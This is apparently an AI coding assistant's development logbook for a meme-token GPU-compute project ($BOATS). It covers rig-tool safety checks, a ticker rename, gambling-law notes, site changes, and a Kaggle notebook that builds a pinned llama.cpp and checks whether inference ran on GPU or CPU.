- `app/hw_inventory.py`, `app/gpu_sensors.py`, `app/gpu_run.py`, `app/phase3_check.py`: each checks first, right after reading its options, before the `--out` name, the card lock, any command, sensor or report (exit 2, nothing on standard output). Each message says what was not done ("running the test command on card0 and saving its report in run0.json", "checking the inventory and 1 run report against the Phase 3 checklist"), names made safe to print. Backstops in `collect_inventory()`, `collect()`, `run()` and `check()`.
- `tests/test_code_before_rig.py` (new, 28 tests). Docs: prototype README section (and a note on 0.5.194's limit), module notes in all four tools, TASKS (and the audit list), ROADMAP, USER_TODO (the inventory step now says what to do on `Refusing`), changelog; version 0.5.195.

**Proof**
- Same repro after the fix: all four printed the problem with its `chmod go-w` fix and exit 2; nothing was saved. After the printed `chmod go-w`, `gpu_run` recorded and saved again.
- **20 of the 26 tests first written fail on 0.5.194's code**, for the right reason (reports saved, the command run, a checklist printed). The 6 that pass: the tool list, `--help` on each of the four, and the hostile-name test (the old card-name check already refused that one).
- **Broke it on purpose 16 ways, 16 caught**: each of the four library backstops removed; each of the four command-line checks removed; the refusal on standard output; exit 1 instead of 2; `rig_refusal` swallowing the error; the "stopped before" words dropped; the file name or card name printed raw; "saving its report" reworded; and "run reports" for a single report. That last one was **missed** at first, so I added a one-report case and it's caught now.
- Lint (ruff): no new findings in the changed files (the 3 older ones in `gpu_sensors.py` and `hw_inventory.py` are unchanged).
- **Run as `nobody` too** (CI runs as an ordinary account): the new file plus the four tools' own tests and `test_code_files`, 201 passed, 2 skipped.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 5,102 passed, 17 skipped, 0 failed (13 m 28 s).** 28 more than 0.5.194's 5,073 + 1 machine-only failure (5,091 + 28 = 5,119 run); the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them).

**Honest limits.** Code already planted has run once before any check, and it runs as you. This stops our tools from making or judging Phase 3 evidence while the door is open, and tells you; if others really had access, throw away reports made then and record again. The reports are still unsigned records, not proof (`proves_inference` stays false). `gpu_probe_cli` (the volunteer probe; saves nothing, decides nothing) and `meme_gallery` (nothing secret) still don't check. Guards against other accounts, not root or anything running as you. No GPU ran here.

**What you learned**
1. **Evidence tools are part of the trust chain.** A report that says "card1 was busy and the answer matched" is only as honest as the code that wrote it. If someone else can change that code, the report proves nothing.
2. **Check before you do anything you can't take back.** `gpu_run` starts a real program on a real card. Refusing *before* the card is locked and the program starts means a refusal leaves nothing behind.
3. **Breaking your own fix finds weak tests.** One deliberate break (a wrong plural in the message) slipped past my first tests. That's what this step is for: it showed a case the tests never tried, and now they do.
4. **A tool's own safety checks can trip you up in testing.** Running the tests as `nobody` with `HOME=/tmp` failed: `gpu_run` correctly refused a shared home folder. The fix was a private test home (mode 700), not weakening the check.

## 2026-12-15 — 0.5.196: Task list sorted, ticker checked, CI actions updated

**Why this, this hour.** CI was already green again (the Dec 13 fix, `d2d0275`, and 20 green runs since). You asked to work through the task list next, so I sorted all 47 open items to find what can be finished without you.

**What shipped**
- `docs/plan/TASKS.md`: a new section at the top that sorts every open item: done now, your decisions, your clicks, needs the rig, parked, blocked on legal and the chain path, ongoing.
- Ticker check (`docs/plan/TICKER-CHECK.md`): `BNH` is already used by at least three other tokens (Build And Hold on BNB Smart Chain, Barbenheimer on Ethereum, one on Coinranking), plus `BNHP`. Keeping `$BNH` is now a decision on your list, with a suggested pick.
- The nine items from the old hash-mining design (ASIC-resistant algorithm, difficulty, testnet, finality, hashrate dashboard, seed nodes, peer limits, chain status page, mining fairness) are marked parked. `docs/POW-ARCHITECTURE.md` already says that design was dropped for the GPU-compute direction.
- CI: `actions/checkout` v4 to v6.1.0 and `actions/setup-python` v5 to v6.3.0 in all three workflows. Both older releases run on Node 20, which GitHub is retiring (the runs showed a deprecation warning). Still pinned to full commit hashes, read from each release tag on github.com.

**Proof**
- `python -m app.workflow_check`: 32 pass, 0 fail (pins, version comments, read-only tokens, one pin everywhere).
- prototype-ci on the pushed commit (see the PR #5 checks).

**What you learned**
1. **Most of a mature task list is decisions, not code.** Of 47 open items, only 2 could be finished without you. The rest wait on a choice, a rig, or a lawyer. Sorting them shows where the real bottleneck is.
2. **A ticker isn't a trademark.** Anyone can launch a token called BNH, and several already have. What protects your holders is one official contract address, published only in places you control.
3. **Pinned actions need updating by hand.** Pinning to a commit hash stops surprise changes, but it also stops fixes and runtime updates arriving on their own. That's the trade the Dependabot question on your list is about.

## 2026-12-16 — 0.5.197: Your first decisions written in

**What you decided:** build your own chain later; keep the casino in the plan with you handling legal; switch away from the `BNH` ticker (thinking HOES or BOATS).

**What shipped**
- `docs/plan/LEGAL-NOTES.md`: the common-law gambling test (consideration, chance, prize), why a casino played with $BNH meets all three once $BNH has value, *Kater v. Churchill Downs* (virtual chips as "something of value"), and California's AB 831 (online sweepstakes casinos banned from 2026-01-01, including those who support them). Sources listed.
- `docs/plan/TICKER-CHECK.md` follow-up: HOES is used by at least three tokens, BOATS by one (plus many BOAT tokens).
- TASKS and USER_TODO updated with your choices; the chain items stay parked until own-chain work starts.

**What you learned**
1. **The common-law test is the starting point, not the finish line.** It tells you what gambling is; state statutes decide what's allowed, and several states now ban models that pass the old test.
2. **Where you are matters most.** The project is based in California, where supporting an online sweepstakes casino became a misdemeanor this year.

## 2026-12-16 — 0.5.198: Scoring, update requests and signers decided

**What you decided:** points of 1 for the demo task and 10 for an AI job; rigs caught cheating stop checking others (`AUDITOR_PICK=trusted-first`); the penalty rule stays off until the repeat check; monthly Dependabot pull requests for the GitHub Actions; two release signers, you plus one.

**What shipped**
- `.github/dependabot.yml`: monthly, GitHub Actions only, at most 2 open pull requests. It starts once it's on `main`.
- TASKS and USER_TODO: five owner decisions ticked off, the exact `.env` lines for the real coordinator, and the signer steps. `.env.example` keeps its defaults on purpose, because CI runs the Quick start word for word from it.

**What you learned**
1. **A template isn't your settings.** `.env.example` is what a fresh copy starts with; your real choices live in your own `.env`, which never goes to GitHub.
2. **Two signers means no single stolen key can ship code.** A rig runs a worker release only when both of you signed it.

## 0.5.199 (2026-12-16): ticker is now $BOATS
- You picked BOATS. Every site page now says $BOATS: titles, share descriptions, FAQs and the tokenomics table, which also says plainly that one small Solana token already uses the name.
- The sail on all four boat graphics says $BOATS, set smaller so the longer word stays inside the sail.
- Code names that start with BNH (settings like `BNH_...` and file formats) stay as they are, because changing them would break running setups for no visible gain.
- Still to do: the two share-card PNGs show the old sail until someone re-renders them from the SVGs.

**What you learned**
1. **A display name and an internal name can differ.** Visitors see $BOATS; the code keeps `BNH_` names, the same way a company can rebrand without renaming its database.
2. **Share cards are pictures.** Link previews on X or Discord use the PNG, not the page text, so a rename isn't finished until that picture is redone.

## 0.5.200 (2026-12-16): front-page carousel
- New "Latest" section on the home page with six slides. Each slide is one of your images plus one update and a button: the $BOATS ticker, the GPU tester list, the logbook, Stay Safe, the Meme Lab and GitHub.
- Your 3 MB PNGs were shrunk to 1200-px WebP files of about 200 KB each, so the page stays fast on phones. Only the first slide loads right away; the rest load as you scroll to them.
- It doesn't slide by itself, so nobody loses their place while reading, and it works with swipe, arrows, dots and the keyboard.
- Two images with "Prestige Worldwide" and the two film-character lookalikes are not on the site yet; that's your call.

**What you learned**
1. **Image weight matters more than code.** One of your original PNGs weighed more than the whole rest of the home page.
2. **Carousels without autoplay are kinder.** Moving slides make people miss the button they were about to tap.

## 0.5.201 (2026-12-16): Kaggle notebook for a free GPU test
- New `kaggle/boatsnhoes-gpu-test.ipynb`. On Kaggle's free T4 or P100 it runs the whole test suite, the hardware inventory, builds llama.cpp with CUDA, downloads and hash-checks the pinned Qwen2.5 0.5B model, runs the repeat check (the same AI job 10 times through the worker's own code) and times the model.
- It's the first time `llm:generate` would actually run on a real GPU. It doesn't replace the RX 470 test: NVIDIA uses CUDA, the rig uses Vulkan.

**What you learned**
1. **Same code, different engine.** llama.cpp has a CUDA engine for NVIDIA and a Vulkan engine for AMD; the project's worker code doesn't care which one it calls.
2. **A repeat check proves repeatability, not correctness.** Ten identical answers mean the card is consistent, which is what re-checking other rigs depends on.

## 0.5.202 (2026-12-16): share pictures say $BOATS
- The two pictures that show when someone shares a link (`og-image.png`, `og-home.png`) had the old $BNH sail. With no SVG renderer here, the sail was repainted straight onto each PNG at the exact spot the SVG puts it (same colours, outline and gradient) with $BOATS in Inter Black. Same 1200×630 size, about the same file size.

**What you learned**
1. **Link previews are cached.** X, Discord and Facebook keep an old preview for a while; their card checkers (or adding `?v=2` to a shared link) make them fetch the new one.

## 0.5.203 (2026-12-17): compliance drafts and a weekly live check
- Ran the live site check on boatsnhoes.meme after the share-picture deploy: 18 of 18 pass (security headers on every page, HTTPS and www redirects, hidden folders return 404, and the share picture is the new 183,244-byte file).
- The site-check workflow now also runs every Monday at 15:17 UTC, so a broken header or redirect shows up within a week without anyone clicking.
- Wrote `docs/plan/COMPLIANCE-DRAFTS.md`: four drafts the owner reviews before anything is built. Each ends with the questions only the owner can answer.

**What you learned**
1. **A scheduled workflow has no inputs.** `inputs.url` is empty on a cron run, so the workflow uses `inputs.url || 'https://boatsnhoes.meme'` to fall back to the live address.
2. **Check the remote branch, not your memory of it.** A local `origin/main` can be stale; fetching `+main:refs/remotes/origin/main` showed the real tip before merging it into drafts.

## 0.5.204 (2026-12-18): approved disclaimer on every page
- The owner's lawyer approved the four drafts in `COMPLIANCE-DRAFTS.md`. The doc now says so at the top, and the approved disclaimer replaced the short "Not an investment" footer line on all eight inner pages and was added under the home page footer.

**What you learned**
1. **Approval of a plan is not the end of it.** Each draft still has open questions (which regions to block, the withdrawal amount that triggers a review), and those answers decide what gets built.

## 0.5.205 (2026-12-18): make link previews fetch the new share picture
- Every `og:image` and `twitter:image` address now ends in `?v=2`. Netlify serves the same file; the networks see a new address and fetch it again.

**What you learned**
1. **A query string is a cheap cache key.** The server ignores `?v=2`, but caches treat it as a different file. Bump the number whenever the picture changes.

## 0.5.206 (2026-12-18): one-tap Kaggle run
- Rebuilt `kaggle/boatsnhoes-gpu-test.ipynb`: a GPU and internet check that stops with a plain message, each step recorded instead of stopping the run, and a final copy-paste results block.

**What you learned**
1. **Fail early, then keep going.** The notebook stops at once if the GPU is off (nothing else works without it), but after that a failed step is written into the results and the run carries on, so one Run All gives the whole picture.

## 0.5.207 (2026-12-18): Kaggle notebook, second try
- First real run on Kaggle found 2x Tesla T4 (compute 7.5) but stopped early: `python3 -m venv` failed at `ensurepip`, so nothing installed, and the llama.cpp CMake step failed.
- Fixes: make the package folder with `virtualenv` (it brings its own pip), point CMake at `/usr/local/cuda/bin/nvcc`, start each build attempt from a clean folder, retry once with `GGML_NATIVE=OFF`, and put the CMake error lines into the results block so the next failure explains itself.

**What you learned**
1. **A results block that says only "FAILED" teaches nothing.** The notebook now copies the actual error lines into what you paste back.
2. **One failure can hide others.** The missing pip made pytest, httpx and the model step all fail; fixing the first error clears the rest.

## 2026-12-18: Kaggle notebook v4 (0.5.208)

The second Kaggle run ended with `NameError: name 'time' is not defined` in the results cell: that cell relied on imports made in cell 1, which hadn't run in that kernel. Now every cell starts with the same short setup block (imports, paths, `sh()` helper, a `step()` guard) and reloads the results from `/kaggle/working/results-summary.json`, saving after every step. Any error inside a step becomes a `FAILED: ...` line in the results instead of stopping Run All. Checked locally: the results cell runs alone in a fresh interpreter, and step 6 with no GPU records `FAILED: IndexError` and carries on.

### What you learned
A notebook cell only sees what earlier cells left in memory. If a kernel restarts or a cell is skipped, that memory is gone, so a cell that has to work every time (like the results printout) must bring its own imports and read saved results from a file.

## 2026-12-18: Kaggle notebook checked in CI (0.5.209)

- Merged `main` into the drafts branch first. `main` (#10) was exactly drafts' 0.5.207 commit, so every conflict was resolved by keeping the drafts side (0.5.208); no lines were lost.
- New `prototype/tests/test_kaggle_notebook.py` (`kaggle-notebook-v1`, 18 tests). It checks, without a GPU: the notebook is clean (nbformat 4, Kaggle GPU and internet on, no saved outputs); every code cell compiles, is numbered in order, starts with the identical setup block, and reads no name it does not define itself; every step sits inside its `with step(...)` guard; the results cell runs alone in a fresh interpreter with and without saved results; a failing step is written into the results and the cell carries on, while a manual stop still stops; the model id, file name and Hugging Face repo match `models/registry.json`, download and pin both check the hash, the clone is this repo's `main`, and the llama.cpp release matches the Kaggle README.
- Proof it catches the real bug: against the 0.5.207 notebook still on `main`, 8 of 18 fail, and the name check lists `time`, `json` and `RESULTS` for the results cell, the exact `NameError` from the second Kaggle run.
- Found while doing it: the fixed notebook is only on the drafts branch, and the Kaggle import link reads `main`. Added a to-do with the drafts-branch link, so the next Kaggle run doesn't repeat the old crash.
- Full suite: 5121 passed, 16 skipped.

### What you learned
1. **A program can read code without running it.** Python's `ast` module turns a cell into a tree; walking it lists every name the cell reads and every name it creates. Anything read but never created would crash with `NameError` in a fresh kernel, and that check takes milliseconds instead of a 25-minute Kaggle run.
2. **Test the fix against the old version.** Running the new tests on the broken notebook and watching them fail is what proves they test the right thing; tests that pass on both versions prove nothing.
3. **"Merged" and "where people get it from" are different questions.** The fix existed, but the import link pointed at `main`, which still had the broken copy.

## 2026-12-18: Kaggle notebook builds one exact llama.cpp commit (0.5.210)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview) and `main` is already inside the drafts branch, so nothing to fix there. Every item in the session's work list (Phases 2, 4, 5, worker keys) was already done; what's left needs the RX 470 rig or an owner decision. So this pass looked at the newest code without an audit: the Kaggle notebook.
- Found: cell 6 ran `git clone --depth 1 -b b6000 ...` and compiled whatever the tag `b6000` pointed at that day. A tag is a label the upstream project can move; a commit hash is the code itself.
- Fixed (`llama-pin-v1`, notebook v5): the cell now fetches commit `4762ad7316dcdec20016ab5985fb46a27902204d` (what `b6000` names today, read with `git ls-remote`, dated 2025-07-27), checks `git rev-parse HEAD` before any `cmake` call, refuses with a plain "not built" line otherwise, fetches again over a folder left from another commit (its old `llama-cli` is never reused), and writes `llama_commit` into the results block. The Kaggle README names the commit.
- Tests: 7 new ones in `tests/test_kaggle_notebook.py` run the real build cell alone with stand-in `git`, `cmake` and `nvidia-smi`: pinned commit builds; other code, a failed fetch, and a leftover folder don't. 8 of the 25 fail on 0.5.209. 8 of 8 deliberate breaks caught (check removed, fetch by tag, short hash, wrong hash, README mismatch, leftover folder reused, git's exit code ignored, clone-by-tag put back). Writing the tests also caught a small bug in the first fix: a failed fetch showed git's error fragment ("fatal: not a") where it should say "nothing".
- Real check: the build cell run here with the real `git` fetched from GitHub in 1.5 s and landed on exactly the pinned commit; only cmake and the GPU were faked. No GPU run; nothing here says the RX 470s work.

### What you learned
1. **A tag is a sticky note; a commit hash is a fingerprint.** `b6000` is a name someone can peel off and stick on different code. The 40-character hash is computed from the code itself, so if the code changes, the hash changes. Pin builds to the hash.
2. **"Trust, but check" in two lines.** Fetching by hash already asks for the right code; checking `rev-parse HEAD` afterwards proves you got it, and also catches an old folder from a previous session.
3. **Tests find bugs in the fix too.** The first version of the fix showed a confusing message when the download failed; a test that ran the real cell caught it before it reached Kaggle.

## 2026-12-18: first green test suite on a Kaggle GPU box (0.5.211)

Owner's v4 run on Kaggle (2x Tesla T4, Python 3.13, main at f1188c0): pinned packages installed in a virtualenv and the full suite passed, 5098 passed, 21 skipped, in 21 min 34 s. The package step was marked failed only because the notebook called `app.deps_check` without its subcommand; v5 calls `app.deps_check installed`, as CI does. The `wrapt` sitecustomize messages come from Kaggle's own Python setup and are harmless.

### What you learned
A step can do its work and still report failure if the last command in it is wrong. Reading the full output, not just the pass or fail line, shows which part actually broke.

Then the rest of the same run: model download, hash check and pin passed; the llama.cpp CUDA build failed twice at `ggml-cuda/CMakeLists.txt:116` (`target_link_libraries(ggml-cuda PRIVATE CUDA::cuda_driver)`), so no llama-cli or llama-bench. Kaggle's toolkit is CUDA 13.0 with CMake 3.31, newer than llama.cpp b6000 (July 2025) expects. v6 builds with `GGML_CUDA_NO_VMM=ON`, tries CUDA 12 first if Kaggle has it, and keeps fuller CMake errors.

### What you learned
Pinning exact versions keeps a build repeatable, but the machine around it still changes: Kaggle moved to CUDA 13, and an older pinned llama.cpp can trip on that. The error line number pointed straight at the one link that failed.

## 2026-12-18: Kaggle's CUDA build checked without a GPU (0.5.212)

- Checked first: PR #11 (drafts into main) is green and `main` is already inside the drafts branch, so nothing to fix. Phases 2, 4, 5 and worker keys were done long ago; what's left on the list needs the RX 470 rig or your decision. The open question that blocks you is whether notebook v6 will build llama.cpp on Kaggle, so this session answered it before you spend another 25-minute run.
- Read the pinned llama.cpp source: line 116 of `ggml-cuda/CMakeLists.txt` is the `CUDA::cuda_driver` link, and it sits inside `if (GGML_CUDA_NO_VMM) ... else()`, so v6's `GGML_CUDA_NO_VMM=ON` skips exactly that line.
- Then built it for real, no GPU: NVIDIA publishes the CUDA 13.0 compiler on PyPI. New `prototype/tools/cuda_build_check.sh --yes` installs six hash-pinned wheels (nvcc 13.0.88, Kaggle's version), fetches llama.cpp b6000 by its exact commit, and builds twice for the T4 (compute 7.5):

```
===== cuda-build-check-v1 =====
llama.cpp:  b6000 = 4762ad7316dcdec20016ab5985fb46a27902204d
nvcc:       Cuda compilation tools, release 13.0, V13.0.88
cmake:      cmake version 3.28.3
CUDA arch:  75 (compile only, no GPU used)
A, v5 flags: reproduced (ggml-cuda/CMakeLists.txt:116, CUDA::cuda_driver not found)
B, v6 flags: built llama-cli and llama-bench in 681 s; llama-cli says: version: 1 (4762ad7)
===============================
```

- Started with no GPU, the built `llama-cli` says `failed to initialize CUDA: CUDA driver version is insufficient` and still prints its version, which is the expected answer on a machine without an NVIDIA driver.
- 8 new tests (`tests/test_cuda_build_check.py`): the script's commit and CMake flags must equal the notebook's, every wheel is one exact hash-checked file with nvcc's three parts from one release, and running it without `--yes` downloads nothing and creates no folder. 7 of 7 deliberate breaks caught (commit, dropped `NO_VMM`, missing hash, mixed nvvm version, dropped `--require-hashes`, removed `--yes` gate, changed shared flag).
- Not shown: running the model, its speed, Kaggle's driver (a CUDA 13 build needs a driver new enough for CUDA 13; the results block already records `driver_version`), or anything about the RX 470s.

### What you learned
1. **Compiling doesn't need the card.** A GPU program is turned into machine code by a compiler that runs on the ordinary CPU; only running it needs the GPU. So a build error can be found on any cheap machine.
2. **Reproduce the failure before trusting the fix.** Build A uses the old settings on purpose. It failing with Kaggle's exact line number proves this test machine behaves like Kaggle, which is what makes build B's success mean something.
3. **Hashes pin downloads, not just code.** The script names each NVIDIA file by its SHA-256 fingerprint, so pip refuses a different file even if it has the same version number.

## 2026-12-18: GPU or quietly CPU? (0.5.213)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig or your decision. So this pass looked at what the next Kaggle run would actually prove.
- Found, by reading the pinned llama.cpp (b6000) source: when CUDA can't start, `ggml_cuda_init` prints one line, `failed to initialize CUDA: ...`, registers no GPU, and llama-cli runs the whole model **on the CPU with exit code 0**. The worker throws llama-cli's log away on purpose (it can repeat a hidden test's prompt). So the Kaggle notebook could have printed a passing repeat check that ran on the CPU, and nothing in the results would say so. Two ways that can happen on Kaggle: the driver supports an older CUDA than the CUDA 13.0 toolkit v6 builds with, or the driver library is only found through `LD_LIBRARY_PATH`, which the worker doesn't pass to llama-cli (a security rule, `llm-run-v1`, left unchanged).
- New `python -m app.llm_device_check` (`llm-device-v1`): runs llama-cli once exactly as the worker does (same environment and flags, fixed prompt "Name one part of a boat.", 8 tokens), keeps the log this one time in a private folder that is deleted afterwards, and reads llama.cpp's own lines: `offloaded 25/25 layers to GPU`, `CUDA0 model buffer size = ...`, `failed to initialize CUDA: ...`. Verdict `gpu`, `partial` or `cpu` with a plain reason and at most 24 evidence lines; a `hint` when `LD_LIBRARY_PATH` is set but not passed. It makes the same refusals as the other rig tools before anything runs. Works for Vulkan too (`Vulkan0` buffers), so it's ready for the RX 470s.
- Kaggle notebook v7: cell 6 records `driver_cuda` (from `nvidia-smi`'s header), lists each toolkit with its version, marks one `newer than the driver`, and builds with one the driver can run first; cell 8 runs the device check before the repeat check and adds `repeat_check_ran_on`. The device check needs the drafts PR merged, since cell 2 downloads the code from `main`; before that, that one step records `FAILED` and the run carries on.
- Tests: 22 in `tests/test_llm_device_check.py` (log lines shaped like the pinned llama.cpp's: a T4 run, a CPU fallback, partial offload, host-only buffers, Vulkan; a stand-in llama-cli that records its arguments, environment and folder), 10 of 10 deliberate breaks caught. 6 new in `tests/test_kaggle_notebook.py` run the real build cell with stand-in `nvidia-smi` and `nvcc`; 6 of 6 deliberate breaks caught (the first try missed one, a removed reorder, because CUDA 12 already came first; a test with an older CUDA 11 driver now catches it).
- Not shown: no GPU here. Nothing says the T4 or the RX 470s run the model; the next Kaggle run's `device_check` line is what will.

### What you learned
1. **"It worked" and "it worked on the GPU" are different claims.** Many programs fall back to a slower path instead of failing. That's friendly for users and dangerous for tests: the test passes, but it tested the wrong thing. The fix is to ask the program where it actually ran, in its own words.
2. **Test the way it will really run.** Running llama-cli by hand from your own terminal gives it your whole environment; the worker gives it a short, safe list. A check that doesn't copy the worker's exact setup could say "GPU" while the worker gets the CPU.
3. **Version numbers have a direction.** A newer driver can run programs built for older CUDA; an older driver can't run programs built for newer CUDA. So the notebook now compares the two numbers before building, instead of finding out 15 minutes later.

## 2026-12-18: Reading the Kaggle results block (0.5.214)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig or your decision. Your next step is a Kaggle v7 run whose block you paste back, so this pass made that block hard to misread.
- The risk: the block has 15 steps on separate lines. A `FAILED` line hides among the `ok` ones, and `llama_bench` can print CUDA speeds even when `device_check` says the worker's own llama-cli fell back to the CPU (llama-bench runs with Kaggle's full environment; the worker gives llama-cli a short, safe one). Read quickly, that run looks like "the GPU works" when it doesn't.
- New `python -m app.kaggle_results results.txt` (`kaggle-results-v1`): each step gets `ok`, `failed`, `missing` or `problem`, then four claims are ticked only from the steps behind them (tests pass on Kaggle; pinned llama.cpp builds with CUDA; the worker's llama-cli used the GPU; the same AI job repeats on that GPU). The RX 470 line is never ticked from Kaggle. A block cut short while copying is refused instead of being judged on half its steps. Output for a made-up CPU-fallback block:

```
  problem  Worker's llama-cli used the GPU         cpu: llama.cpp found no GPU: failed to initialize CUDA: ...
  problem  Same AI job repeats                     10 answers, 0 failed runs, ... but it ran on cpu, not the GPU (see device_check)
  ok       Speed (llama-bench)                     pp512 10584.16 ± 49.89 t/s on CUDA, ... (doesn't speak for the worker; device_check does)

What this run shows:
  [x] The project's test suite passes on Kaggle's Python
  [x] llama.cpp (pinned commit) builds with CUDA
  [ ] The worker's own llama-cli run used the GPU
  [ ] The same AI job repeats on that GPU under the current rule
  [ ] Anything about the RX 470s, AMD drivers or Vulkan (never, from Kaggle)
```

- Tests: 53 in `tests/test_kaggle_results.py`. Two keep the checker tied to the notebook: its version, pinned commit and markers must match, and every key the notebook writes must be one the checker judges, so a new notebook step can't go unchecked. 14 deliberate breaks: 12 caught, 2 change nothing (a second guard behind the first). Writing the tests caught a bug in the first draft: the device check's "merge the drafts PR" advice was never shown, because the plain `FAILED` rule ran first.
- Not shown: no real v7 block exists yet; the test blocks are made up in the notebook's shape. Nothing here says anything about the T4 or the RX 470s.

### What you learned
1. **A checklist only helps if the boxes are honest.** Each claim is ticked from specific evidence (e.g. GPU needs `device_check = gpu`), never from a number that merely looks good.
2. **Two measurements, two environments.** llama-bench and the worker run the same program in different surroundings, so one can use the GPU while the other quietly doesn't. Trust the one that copies how the real thing runs.
3. **Refuse half a picture.** Copying from a phone often cuts text short. Saying "copy the rest" beats judging the half you got, because the missing half is usually the end, where the GPU steps are.

## 2026-12-18: Links to other sites checked (0.5.215)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle v7 run, or your decision. So this pass took the one website item still half open that needs no decision: the roadmap's "verify ... outbound links" (the checker said "outbound links to other sites aren't fetched").
- The site links out to 8 addresses: the GitHub repo (in every footer), 5 files or folders inside the repo (`docs/ROADMAP.md`, `docs/plan/README.md`, the threat model, the prototype doc, `reports/`), "open an issue", and ncpgambling.org on the casino page. The real risk: moving or renaming one of those docs makes a 404 on the live site, and nothing would notice.
- `site_check static` (`outbound-links-v1`, runs in CI on every push) now fails: a plain `http://` link off the site; a new-tab link without `rel="noopener"`; a link into this repo at `blob/main/...`, `raw/main/...` or `tree/main/...` whose file or folder isn't in the repo (capitals ignored, `%20` decoded, `..` and symlinks out of the repo refused). A link to another branch is a note.
- `site_check live --outbound` asks each address once, without following redirects: 2xx or a redirect passes (GitHub's "new issue" sends visitors to sign in), 404/410 fails, and 403/429/5xx/no answer are only notes, since many sites turn robots away. The weekly `site-check` workflow now passes `--outbound`.
- Result on today's pages: `PASS outbound 8 other-site addresses (5 into this repo): all https, new tabs safe, repo files exist`.
- Tests: 15 new in `tests/test_site_check.py` (52 in the file). 20 deliberate breaks: 19 caught alone; the `..` check is a second guard behind the "stays inside the repo" check, so removing it alone changes nothing, and removing both is caught. One test first reached for the real network (the CLI kept its own copy of the fetcher); it now gets a fake fetcher, so no test touches the internet.
- Not shown: no outbound run against the real sites yet (this sandbox can't reach them); the next Monday workflow run is the first. Homepage and its copy unchanged. Still open on that roadmap line: the homepage canonical link (your page, your call).

### What you learned
1. **Your site can break without you changing it.** A link is a promise about someone else's page, including your own repo's files. Moving `docs/ROADMAP.md` would have left a dead link on the live homepage; now CI fails before that can merge.
2. **Check what you own strictly, what you don't gently.** Files in your own repo can be checked offline, every push, with no false alarms. Other websites can be down or block robots for a day, so for them only "404, the page is gone" turns the check red; everything else is a note to look at.
3. **A test that touches the internet is a flaky test.** The first version of one test quietly tried to reach a real address. Feeding the checker a fake web means the test gives the same answer every time, anywhere.

## 2026-12-18: The GPU-or-CPU check waits its turn for a card (0.5.216)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle v7 run, or your decision. So this pass audited the newest rig tool, `llm_device_check` (0.5.213), against the rules every older rig tool already follows (code audit hundred-and-twentieth pass).
- Found: it runs llama-cli **exactly like a worker, on the worker's card**, but never took the card lock. The worker (0.5.149), `repeat_check collect` and `gpu_run` (0.5.150) all take it. Shown on 0.5.215 by the new tests: with another process holding card 0, the device check started llama-cli on card 0 anyway, and a stand-in llama-cli that tried both cards from its own process found both free. On a 4 GB RX 470 that's two copies of the model on one card: the worker's job (maybe a hidden test, where failing is a strike against an honest rig) or the check fails to load or crawls, and the check could then say `cpu` for a card that works.
- Fixed (`card-lock-v3`): the device check follows the worker's rule (card N; every card when `LLM_VK_DEVICE` is unset; nothing when `LLM_GPU_LAYERS=0`). It's taken after the file checks, before the private folder or llama-cli, and held until llama-cli has ended (timeouts and Ctrl-C included). A busy card is refused with exit 2, naming the card and process (`Nothing was run.`); the report gains `card_lock`. The busy message every tool prints now lists `llm_device_check` too.
- Tests: 17 in `tests/test_card_lock_device.py`; **15 fail on 0.5.215**. 11 deliberate breaks of the fix: **10 caught**. The 11th (taking the lock after making the private folder) changes nothing anyone can see, because the folder is deleted on refusal either way. Related suites (card lock, repeat check tools, device check, Kaggle notebook, CLI help, docs commands): 178 passed.
- Kaggle unaffected: the notebook runs the device check and the repeat check one after the other, never together.
- Not shown: stand-in llama-cli only; no GPU here, nothing about the T4 or the RX 470s.

### What you learned
1. **New code has to follow the old rules too.** The card lock was added months of versions ago for three tools; the fourth tool, written later, forgot it. An audit that asks "what rules do all the others follow?" finds this faster than reading the new code alone.
2. **A check that disturbs what it checks can lie.** Running the GPU test on a card a worker is busy with can make the *test* fail (out of memory, falls back to CPU) and also break the *worker's* real job. Taking turns keeps both honest.
3. **Not every "deliberate break" should fail a test.** If a change makes no visible difference (a temp folder made then deleted), forcing a test to notice it would test the code's wording, not its behaviour. Writing down "this break changes nothing" is the honest result.

## 2026-12-18: A second Run All on Kaggle reports itself, not the run before (0.5.217)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. So this pass audited the Kaggle notebook and its results reader (code audit hundred-and-twenty-first pass) for the most likely thing you'll do next: press **Run All again** in the same Kaggle session (for example after merging the drafts PR so the device check exists on `main`).
- Kaggle keeps `/kaggle/working` between Run Alls, and the project's tools never write over a file. Found on v7, each shown by a test that replays a second run:
  1. **Old repeat-check read as new.** `repeat_check compare --out repeat-check.json` refused the file left from the first run, and the cell then read that *old* report back, tagged with the *new* device check's verdict. An old CPU run could be shown as "repeats on the GPU".
  2. **Old project code kept.** Cell 2 only cloned when the `bnh` folder was missing, so a pull request merged between runs never reached Kaggle; the reader would keep telling you to "merge the drafts" after you had.
  3. **A failed download looked fine.** If the clone failed, `git log`'s error text was recorded as the commit and the reader showed "main at fatal: ..." as ok.
  4. **False failure.** The old `inventory-kaggle.json` made the hardware-report step fail.
  5. **Wrong toolkit named.** The reader judged the first CUDA toolkit *tried*; if that one failed and a toolkit newer than the driver built llama-cli, it still said ok.
- Fixed (notebook v8, `kaggle-rerun-v1`; reader `kaggle-results-v2`): fresh clone of `main` every run with both exit codes checked; old reports deleted before their tools run; `repeat_check_ran_on` and `llama_built_with` cleared at the start of their steps; a model file already downloaded is kept but the pin hashes it against the model page again (`already here, hash matched, pinned`); the build writes which toolkit made llama-cli into `build/bnh-built-with.txt`, and a kept build without that note (or built for another card) is rebuilt. The reader judges that toolkit against the driver and wants a real `git log --oneline` line.
